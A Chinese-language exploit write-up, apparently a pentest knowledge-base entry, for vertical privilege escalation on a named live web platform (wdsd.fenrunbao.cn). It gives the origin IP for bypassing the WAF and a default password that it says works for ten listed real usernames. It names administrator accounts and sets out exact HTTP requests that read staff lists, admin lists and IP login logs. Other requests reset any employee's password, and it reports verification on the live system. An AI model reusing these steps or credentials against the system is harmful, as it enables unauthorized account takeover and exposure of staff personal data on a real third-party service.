# fenrunbao wdsd 代理商垂直越权（角色仅菜单渲染层区分，功能页零校验）+ 任意员工口令重置为固定默认 888888

## 前置条件
1. 目标可达；建议直连源站 47.99.166.9 绕阿里云 WAF（HTTP 80 / HTTPS 均可）：`curl --resolve wdsd.fenrunbao.cn:80:47.99.166.9`。
2. 任意已登录员工会话即可：默认口令 888888 全账号可用（抽测 haikepos / weizhineng / guoliang / shuaxin / 1999999999 / 14555667 / 123455678 / 101 / 523 / test 共 10 个账号 888888 全部 302 登录成功）。登录页存在用户名枚举 oracle（见 kb `fenrunbao-wdsd-login-weak-password-username-oracle`）。

## 漏洞原理
平台只在 home.aspx 菜单渲染层按 Role 区分子账号角色（Role=13 代理商仅渲染 6 个菜单），功能页（.aspx）与特权按钮事件不做任何服务端角色校验——拿到任意低权会话后直接访问管理页 URL、直接 POST 特权事件即可，形成垂直越权（读写全通）。

## 复现步骤
1. **登录**：GET / 提取 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` →
   `POST / Content-Type: application/x-www-form-urlencoded`，body `__VIEWSTATE=<VS>&__VIEWSTATEGENERATOR=<VG>&Name=523&Pwd=888888&Submit1=确定`
   → `302 Found Location: /home.aspx` + `Set-Cookie: .ASPXAUTH=...`（部分登录还回 `EmployeeId` Cookie）。
2. **越权读人员管理**：`GET /SystemEmployee.aspx?MainMenuId=5`（带 .ASPXAUTH）→ 200 / 44123B，148 个员工全量列表（用户名/姓名/手机/状态，「每页12条/共148条」），而该 523 会话的 home.aspx 只渲染 6 个代理商菜单。
3. **越权读系统管理员名单**：`GET /SystemGuanLiYuan.aspx?CheckType=CheckBox` → 200 / 27578B（ruiyinxin / xinyonghu / lkl123456 等系统管理员账号）。
4. **越权读登录日志**：`GET /SystemLog.aspx?CheckType=CheckBox` → 200 / 40055B，共 228 条登录日志（含来源 IP）。
5. **越权读主菜单配置**：`GET /SystemMainMenu.aspx?CheckType=CheckBox` → 200 / 212352B。
6. **越权写（「初始密码」= 把选中员工口令重置为固定默认 888888）**：
   `POST /SystemEmployee.aspx?MainMenuId=5`，body：`__VIEWSTATE=<VS>&__VIEWSTATEGENERATOR=<VG>&__EVENTTARGET=ControlButton1$ButtonUpdate&DataGrid1$SmartGridView1$ctl05$DataGridRowId=on`
   → 200 + `<script>alert('初始密码成功！')</script>`。`ctl05` 对应 DataGrid 第 4 行（ctl03=第2行…），行号即被重置的员工。

## 重置生效闭环验证（证明不是只弹提示）
- 523 会话 `POST /SystemSetPassword.aspx`：`OldPassword=888888&NewPassword=Qa9x7T2m&NewPasswordEnter=Qa9x7T2m&__EVENTTARGET=ControlButton1$ButtonUpdate` → alert('更新成功！！')。
- 复登对照：523/888888 → alert('密码出错!!')；523/Qa9x7T2m → 302 /home.aspx。
- 用任一会话执行第 6 步「初始密码」选中 523 后复登：523/888888 → 302 恢复；523/Qa9x7T2m → alert('密码出错!!')。证明特权重置真实把口令改回 888888，且代理商角色就能触发。

## 危害
任何能猜到/枚举登录名者，可用 888888 登进任意员工账号（含跨机构租户员工），横向掌握厂商系统管理数据（管理员名单、228 条含 IP 的登录日志、全量员工联系方式）并重置任意员工口令取得账号控制权。

## 判据
- 登录成功 = 302 /home.aspx + Set-Cookie .ASPXAUTH。
- 垂直越权读成立 = 代理商 Role=13 会话直接 200 读到 SystemEmployee/SystemGuanLiYuan/SystemLog/SystemMainMenu 管理页。
- 越权写成立 = alert('初始密码成功！') 且复登确认口令恢复 888888。

## 失败时常见原因
- 302 跳登录页 = .ASPXAUTH 缺失/过期，重新登录。
- POST 特权动作缺 `__VIEWSTATE`/`__VIEWSTATEGENERATOR` → 服务端事件不触发，页面原样返回无 alert。
- `ctl0N` 行号选错 → 重置了别的账号；先数清 DataGrid 行与 ctl 编号对应关系。
- 经平台代理可能被 WAF/代理链拦，直连源站最稳。

## 实测证据（2026-11-04 10:00–10:12 +08，macOS curl 8.7.1 --resolve wdsd.fenrunbao.cn:80:47.99.166.9 直连源站，留档 data/tasks/14/i2899/pg_*.html、emp523_*.html、p523_*.html）
- 登录：POST Name=523&Pwd=888888 → 302 /home.aspx + .ASPXAUTH。
- 越权读四页全部 200（44123B / 27578B / 40055B / 212352B），代理商菜单仅 6 项对照成立。
- 越权写：POST __EVENTTARGET=ControlButton1$ButtonUpdate + ctl05 DataGridRowId=on → alert('初始密码成功！')。
- 闭环：改密 Qa9x7T2m → 888888 报错；「初始密码」后 888888 恢复 302、Qa9x7T2m 报错。
- 弱默认：10 个抽测账号 888888 全部登录成功。